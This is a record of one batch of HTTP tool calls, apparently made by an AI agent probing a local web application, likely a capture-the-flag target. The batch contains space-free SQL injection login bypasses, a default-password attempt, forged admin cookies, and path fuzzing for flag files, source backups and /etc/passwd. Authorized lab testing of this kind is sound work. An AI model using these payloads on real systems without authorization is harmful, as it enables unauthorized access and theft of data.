# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_sqli_nospace","params":{"form":{"password":"x","username":"admin'||1#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"login.php 无空格 SQLi 恒真尝试","tool_name":"do_http_request"},{"identifier":"login_password_inject","params":{"form":{"password":"x'||1#","username":"admin"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"password 字段注入尝试","tool_name":"do_http_request"},{"identifier":"login_weak_admin","params":{"form":{"password":"admin","username":"admin"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"admin/admin 弱口令基线","tool_name":"do_http_request"},{"identifier":"index_cookie_admin","params":{"headers":{"Cookie":"admin=1; role=admin; user=admin; username=admin"},"method":"GET","timeout":10,"url":"http://127.0.0.1:8080/index.php"},"reason":"测试是否依赖客户端 Cookie 判断登录","tool_name":"do_http_request"},{"identifier":"search_get_method","params":{"method":"GET","query":{"username":"admin"},"timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"search.php GET 参数路径是否不同","tool_name":"do_http_request"},{"identifier":"fuzz_more_paths","params":{"concurrent":8,"exclude-code":"404","fuzztag":true,"max-body-size":250,"method":"GET","timeout":10,"url":"http://127.0.0.1:8080{{params(p)}}","variables":{"p":["/home.php","/dashboard.php","/welcome.php","/panel.php","/account.php","/me.php","/flag.txt","/flag","/secret.php","/logout.php","/check.php","/server-status","/server-info","/phpinfo","/beta.php/","/admin/index.php","/index.phps","/search.phps","/login.phps","/search.php.txt","/login.php.txt","/search.txt","/apache2.conf","/passwd","/etc/passwd"]}},"reason":"第二轮路径/敏感文件枚举","tool_name":"do_http_request"}]}
```

